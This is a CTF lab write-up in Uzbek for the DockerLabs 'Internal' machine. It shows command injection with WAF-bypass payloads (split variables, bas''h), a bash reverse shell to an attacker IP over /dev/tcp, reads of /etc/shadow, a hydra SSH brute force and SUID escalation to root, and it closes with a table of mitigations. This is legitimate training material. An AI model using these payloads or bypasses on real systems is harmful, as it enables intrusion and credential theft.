# 🗄 Internal — CTF | DockerLabs

> _"Military-grade backup & vault system. Your data, your keys, your control."_

[DockerLabs](https://dockerlabs.es/) platformasidagi zaif **Internal** mashinasi uchun writeup. Dastlabki rekognossirovkadan **root** gacha bo'lgan to'liq yo'l — virtual host, WAF ortidagi command injection, ustalik bilan WAF chetlab o'tish, SSH brute force va maxsus SUID binary orqali.

|  |  |
|---|---|
| **Platforma** | DockerLabs |
| **Qiyinlik** | O'rta |
| **Texnikalar** | Veb-recon · vhost fuzzing · Command injection · WAF bypass · Reverse shell · SSH brute force (hydra) · SUID binary privesc |
| **Nishon IP** | `172.17.0.2` |
| **Hujumchi IP** | `172.17.0.1` |

* * *

## 📑 Mundarija

1. [Rekognossirovka](#-1-rekognossirovka)
2. [Veb-enumeratsiya va vhost fuzzing](#-2-veb-enumeratsiya-va-vhost-fuzzing)
3. [WAF ortidagi command injection](#-3-waf-ortidagi-command-injection)
4. [WAF ni o'rganish va chetlab o'tish](#-4-waf-ni-organish-va-chetlab-otish)
5. [Reverse shell va enumeratsiya](#-5-reverse-shell-va-enumeratsiya)
6. [`vault` ga aylanish — SSH brute force](#-6-vault-ga-aylanish--ssh-brute-force)
7. [Imtiyozlarni oshirish — SUID `vaultctl`](#-7-imtiyozlarni-oshirish--suid-vaultctl)
8. [Hujum zanjiri](#-hujum-zanjiri)
9. [Himoya choralari](#-himoya-choralari)
10. [Manbalar](#-manbalar)

* * *

## 🔍 1. Rekognossirovka

Xizmatlarni skanerlashdan boshlaymiz.

```bash
nmap -sV -sC 172.17.0.2
```

![nmap skanerlash](assets/01-nmap.png)

Ikkita port ochiq — **22/tcp** (OpenSSH 9.6p1) va **80/tcp** (Apache 2.4.58). HTTP sahifa `http://internal.dl` ga yo'naltiradi, shuning uchun uni `/etc/hosts` ga qo'shamiz va vebdan boshlaymiz.

* * *

## 🌐 2. Veb-enumeratsiya va vhost fuzzing

Sayt — "backup & vault" mavzusidagi sahifa, ko'plab *"military-grade / AES-256 encryption"* matnlari bilan, lekin asosiy hostda hujum qilish uchun hech narsa yo'q.

![internal.dl veb-sahifasi](assets/02-website.png)

Shuning uchun `internal.dl` domenida virtual hostlarni qidiramiz:

```bash
ffuf -u http://172.17.0.2 -H "Host: FUZZ.internal.dl" -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt
```

![vhost fuzzing](assets/03-vhost-ffuf.png)

`backup` vhost topildi. `backup.internal.dl` ni `/etc/hosts` ga qo'shamiz va ochamiz.

* * *

## 💉 3. WAF ortidagi command injection

`backup.internal.dl` — bu **SysVault Backup Manager**.

![backup paneli](assets/04-backup-panel.png)

Unda **Directory Inspector** bor — u yo'lni qabul qiladi va unga shell buyrug'ini bajaradi (**"SHELL EXEC"** yorlig'iga e'tibor bering). Bu command injection, lekin oldida WAF turibdi. Ochiq injeksiya bloklanadi:

```
/etc/shadow | cat /etc/shadow
```

![WAF bloklashi](assets/05-waf-block.png)

*"Blacklist: Dangerous command detected in path."* Shuning uchun taxmin qilish o'rniga, WAF aslida nimani bloklashini **o'rganamiz**.

* * *

## 🧩 4. WAF ni o'rganish va chetlab o'tish

Pipe `|` **ruxsat etilgan**, demak inyeksiya qila olamiz. WAF buyruq nomlarini (`cat`, `bash`, …) substring sifatida bloklaydi, shuning uchun birinchi chetlab o'tish — buyruq nomini o'zgaruvchilarga bo'lish, shunda bloklangan so'z kiritmada umuman ko'rinmaydi:

```
/home | a=c b=at $a$b /etc/shadow
```

![o'zgaruvchiga bo'lib RCE](assets/06-varbuild-rce.png)

Ishladi — `cat` `/etc/shadow` ni o'qiydi (ruxsat rad etilgan, lekin buyruq bajarildi). **RCE tasdiqlandi.**

Reverse shell uchun `bash` kerak, o'zgaruvchilarni o'rnatish uchun esa ajratgich kerak. `;` ni sinab ko'ramiz:

```
/home | b=ba;s=sh;$b$s -c "..."
```

![nuqta-vergul bloklandi](assets/07-semicolon-block.png)

*"Suspicious operator detected."* — `;` va `&&` filtrlangan, shuning uchun o'zgaruvchi hiylasi shell uchun ishlamaydi.

### Ishlaydigan bypass — bo'sh qo'shtirnoqlar

O'zgaruvchilar o'rniga `bash` so'zini **bo'sh qo'shtirnoqlar** bilan buzamiz (`bas''h`). Shell ishga tushganda `''` ni olib tashlaydi, shuning uchun u baribir `bash` ni ishga tushiradi, lekin WAF bu so'zni hech qachon ko'rmaydi. `;` kerak emas — pipe allaqachon ruxsat etilgan:

```
/var/log | bas''h -c 'bas''h -i >& /dev/tcp/172.17.0.1/4444 0>&1'
```

![reverse shell payload](assets/08-revshell-payload.png)

> ⚠ **Muhim tafsilot:** so'zma-so'z substringlarga mos keladigan blacklist WAF ni yengish oson, chunki shell kiritmani WAF ko'rgandan **keyin** normallashtiradi. `bas''h`, `b\ash`, `$a$b` va `${IFS}` — hammasi filtr bloklamoqchi bo'lgan o'sha buyruqqa aylanadi.

* * *

## 🐚 5. Reverse shell va enumeratsiya

Listener shellni qabul qiladi. TTY ni barqarorlashtiramiz va SUID binarylarni qidiramiz:

```bash
# listener
nc -lvnp 4444
# tty yangilash
python3 -c 'import pty;pty.spawn("/bin/bash")'
# Ctrl-Z, so'ng: stty raw -echo; fg , so'ng: export TERM=xterm
find / -perm -4000 -type f 2>/dev/null
```

![www-data shell + SUID](assets/09-shell-suid.png)

Hammasi standart, `/usr/local/bin/vaultctl` dan tashqari — bu **maxsus SUID binary**. Ammo biz uni ishga tushirolmaymiz — u `-rwsr-xr--` bo'lib, `root:vault` egaligida, biz esa `www-data` miz (`vault` guruhida emasmiz). Shuning uchun avval **`vault`** bo'lishimiz kerak.

* * *

## 🔑 6. `vault` ga aylanish — SSH brute force

`/opt` ni ko'rib chiqamiz:

```bash
ls -la /opt
more /opt/.vault_pass.txt
```

![vault parol ro'yxati](assets/10-vaultpass-wordlist.png)

`/opt/.vault_pass.txt` — nomzod parollar ro'yxati. 22-port ochiq va `vault` foydalanuvchisi bor — demak bu SSH kirishni brute force qilish uchun wordlist:

```bash
hydra -l vault -P vaultpass ssh://172.17.0.2
```

![hydra](assets/11-hydra.png)

Parol topildi: **`Yk8$pZ5@cN4!`**

* * *

## 👑 7. Imtiyozlarni oshirish — SUID `vaultctl`

`vault` sifatida SSH orqali kiramiz va shunchaki SUID `vaultctl` ni ishga tushiramiz. U root egaligida va SUID biti o'rnatilgan, shuning uchun uni ishga tushirish to'g'ridan-to'g'ri root shell beradi — boshqa hech narsa kerak emas:

```bash
ssh vault@172.17.0.2
/usr/local/bin/vaultctl
whoami   # root
```

![vault dan root ga](assets/12-vault-to-root.png)

Root shell qo'lga kiritildi. Flagni olamiz:

```bash
more /home/vault/flag.txt
```

![flag](assets/13-flag.png)

```
FLAG{CMD_1NJ3CT10N_M4ST3R_W4F_BYP4SS3D}
```

🎉 **Tizim egallab olindi.**

* * *

## 🧩 Hujum zanjiri

```
Veb-recon  ──►  vhost: backup.internal.dl  ──►  Directory Inspector (SHELL EXEC)
                                                       │
                                  WAF bypass (bas''h + pipe)  ──►  RCE / reverse shell
                                                       │
                                                       ▼
                            www-data  ──►  SUID vaultctl (root:vault, hali ishlatolmaymiz)
                                                       │
                       /opt/.vault_pass.txt  ──►  hydra SSH  ──►  vault : Yk8$pZ5@cN4!
                                                       │
                                        vaultctl (SUID root) ishga tushirish  ──►  🏁 ROOT
```

* * *

## 🛡 Himoya choralari

| Kamchilik | Tavsiya |
|---|---|
| Foydalanuvchi kiritmasidan shell buyrug'i qurilishi (Directory Inspector) | Foydalanuvchi kiritmasini hech qachon shellga bermang; xavfsiz API va qat'iy allow-list ishlating |
| So'zma-so'z substringlarga mos keluvchi blacklist WAF | Blacklistlarni chetlab o'tish mumkin; allow-list afzal va injeksiyaning o'zini tuzating, alomatlarini emas |
| `/opt` da hammaga o'qiladigan parol ro'yxati | Parol ro'yxatlarini diskda saqlamang; maxfiy fayllarga ruxsatlarni cheklang |
| Zaif / brute force qilinadigan SSH paroli | Kuchli parol, rate-limiting / fail2ban va kalit asosidagi autentifikatsiyani joriy qiling |
| Oson root shell beruvchi SUID binary | Maxsus SUID yordamchilaridan qoching; kerak bo'lsa, imtiyozni tushiring va har bir amalni validatsiya qiling |

* * *

## 📚 Manbalar

- [GTFOBins](https://gtfobins.github.io/)
- [PayloadsAllTheThings — Command Injection](https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Command%20Injection)
- [DockerLabs](https://dockerlabs.es/)
